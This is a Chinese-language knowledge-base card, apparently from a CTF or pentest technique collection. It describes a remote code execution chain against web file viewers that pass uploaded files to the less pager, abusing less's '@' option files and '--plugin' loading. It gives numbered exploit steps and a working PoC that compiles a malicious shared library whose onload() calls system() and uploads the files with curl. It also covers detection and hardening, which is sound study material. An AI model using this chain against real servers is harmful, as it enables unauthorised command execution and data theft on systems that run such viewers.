---
id: web-generic-file-upload-less-options-file-plugin-rce
title: less 分页器选项文件与插件加载 RCE：上传 @选项文件与恶意 .so，让 less 执行 --plugin 的 onload 加载任意命令
type: scenario
domain: web
path: web/generic/file-upload
technique: less-options-file-plugin-onload-rce
tags:
- web
- file-upload
- rce
- less
- pager
- plugin
- dlopen
- options-file
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1124
  verified_at: '2026-12-13T06:37:08+08:00'
  notes: 已对照原文与图07/08核对：上传界面与 less 在线查看(图07)、上传 plugin.so/.a/@.a 后回显 ls / 结果(图08)；原文命令 plugin.so 导出 onload 调 system、.a 内容 -s --plugin ./plugin.so ./@.a、ar 造 @.a、@.a 须最后上传，卡内一致；less @选项文件 与 --plugin 为原文方案并含 worker 本机 less 643 局部佐证，onload/sink 与目标行为相符，置信度 medium 合理。无比赛名与来源/URL，未设版本(插件支持取决于构建)。dedup 候选无同链。
url: /docs/web/generic/file-upload/web-generic-file-upload-less-options-file-plugin-rce/
draft: false
kb_aliases:
- less @选项文件
- less --plugin 插件 RCE
- less 文件查看器 RCE
- 上传文件触发 less 插件加载
- onload 共享库命令执行
- 分页器参数注入
---

## 一句话结论

当 Web 服务把用户上传的文件交给 `less` 分页器查看时，可滥用 less 的“`@` 选项文件”语法：上传一个内容为 `--plugin ./plugin.so` 的选项文件与一个导出 `onload()` 的恶意共享库，再把 `@选项文件` 作为一个上传文件参数传给 less——less 解析选项时用 `dlopen` 加载攻击者上传的 `.so` 并调用 `onload()`，从而在“查看文件”过程中以服务进程权限执行任意命令。

## 原理

- **less 的 `@` 参数文件**：命令行参数若以 `@` 开头，剩余部分被视为“选项文件”路径，less 按内容逐项解析为命令行选项（本机 less 643 实测：`less @opts` 不会报文件不存在错误，而是按选项解析）。因此只要能让 less 的参数里出现 `@.a`，就能让 less 读取同目录下攻击者上传的 `.a` 文件内容作为选项。
- **less 的插件加载**：less 支持 `--plugin <path>` 选项加载动态插件库；未编译该特性的版本会明确提示 `There is no plugin option`（说明该选项在支持插件构建中真实存在）。加载插件时 less 会 `dlopen` 该共享库并调用其导出的 `onload(void *)`。若 `onload` 内调用 `system()`，即获得命令执行。
- **组合链**：上传三个文件：
  1. `plugin.so`：`void onload(void *v){ system("..."); }` 编译出的共享库；
  2. `.a`：内容一行 `-s --plugin ./plugin.so ./@.a` 的选项文件；
  3. `@.a`：一个普通可查看文件（原文用 `ar rc ./@.a /dev/null` 造归档）。
  服务端把上传文件作为 less 的参数时，`@.a` 触发选项文件解析，`.a` 内容让 less 以 `-s --plugin ./plugin.so ./@.a` 启动，加载插件并执行 `onload`，同时打开 `./@.a` 作为查看对象。
- **为什么需要“文件查看”入口**：这套参数只在 less 自身的命令行解析阶段生效，攻击者必须能影响传给 less 的文件名/参数顺序（典型是“上传后自动 less 查看”的在线查看器）。
- **上传顺序**：原文强调 `@.a` 必须是最后一个上传/参数文件——less 顺序处理参数，`@` 选项文件被解析后其内容（含 `./@.a` 查看目标）才生效；顺序错乱时选项文件不会被当作参数展开。
- **边界**：目标 less 必须编译启用插件支持；服务端需把上传文件名传入 less 参数且未过滤 `@`/`--plugin`；若以 LESSSECURE 或其等价的受限模式运行、或在沙箱中禁用 dlopen，则失效。该链与 lesspipe（LESSOPEN 预处理器）的脚本注入不同，核心是 less 选项文件 + 插件加载。

## 触发条件

- Web 应用提供“文件查看/预览”功能，用户上传的多个文件最终作为 less 的参数被打开，文件名和顺序有一定可控性。
- 目标系统 less 编译支持 `--plugin`（可加载共享库并调用 `onload`）。
- 能上传 `.so` 与选项文件到同一目录（或插件路径可控）。
- 服务进程具备执行系统命令的环境（非只读/无 exec 沙箱）。

## 利用步骤

1. 编写插件源码 `void onload(void *v){ system("ls / -alh"); }`，用 `gcc -fPIC -shared -o plugin.so -xc -` 编译。
2. `ar rc ./@.a /dev/null` 生成一个可被 less 查看的归档文件。
3. 写选项文件 `.a`：`-s --plugin ./plugin.so ./@.a`。
4. 上传 `plugin.so`、`.a`、`@.a` 三个文件，保证 `@.a` 最后（浏览器多选顺序不可靠时用 curl/脚本固定顺序）。
5. 服务端 less 解析 `@.a` → 读 `.a` 选项 → 加载 `plugin.so` → `onload` 执行 `ls /`；把命令换成 `cat /flag` 再上传一次取得结果。

## PoC

```bash
printf '#include <stdlib.h>\nvoid onload(void *v){ system("id"); }' \
  | gcc -fPIC -shared -o plugin.so -xc -
ar rc ./@.a /dev/null
printf -- '-s --plugin ./plugin.so ./@.a\n' > .a

# 按顺序上传：plugin.so、.a、@.a（@.a 必须最后）
curl -s -F 'files=@plugin.so' -F 'files=@.a' -F 'files=@./@.a' http://target/
```

## 变体与关联

- 与 lesspipe（`LESSOPEN`/`LESSCLOSE` 预处理器）相关但不同：lesspipe 是在打开压缩/归档文件时调用外部脚本，若脚本拼接不当可命令注入；本卡滥用的是 less 自身的 `@` 选项文件与 `--plugin` 插件加载。
- 同类“查看器/解压器参数注入”思路：`tar --to-command`、`ar` 的 MRI 脚本、vim modeline 等，都是让工具把攻击者文件内容当作选项/脚本来解释。
- 上传链路的文件名校验、扩展名白名单、上传目录可执行权限与同目录写入能力是本链成立的关键前置。
- 边界：插件选项依赖 less 构建；受限模式/沙箱/只读挂载会阻断；上传顺序与文件名（点开头的 `.a`）需按目标调试。

## 检测与防御

- **检测**：上传目录出现 `.so` 与点开头的选项文件；进程命令行中出现 `less` 且参数含 `@` 或 `--plugin`；less 进程加载非系统路径的共享库（ldd/audit 记录 dlopen）；查看文件请求后紧接命令执行。
- **修复**：不要直接把用户上传的文件名/路径拼进 less 参数；为查看功能设置固定文件名或使用不解释 `@`/`--plugin` 的渲染方式（文本转义后自行输出）；上传目录禁止执行/加载，使用独立低权限进程与 seccomp 限制 exec。
- **加固**：以受限模式运行 less（LESSSECURE 等），禁用插件构建；对上传文件做扩展名与内容校验；把查看器放在容器内但限制 dlopen 与外部命令执行。
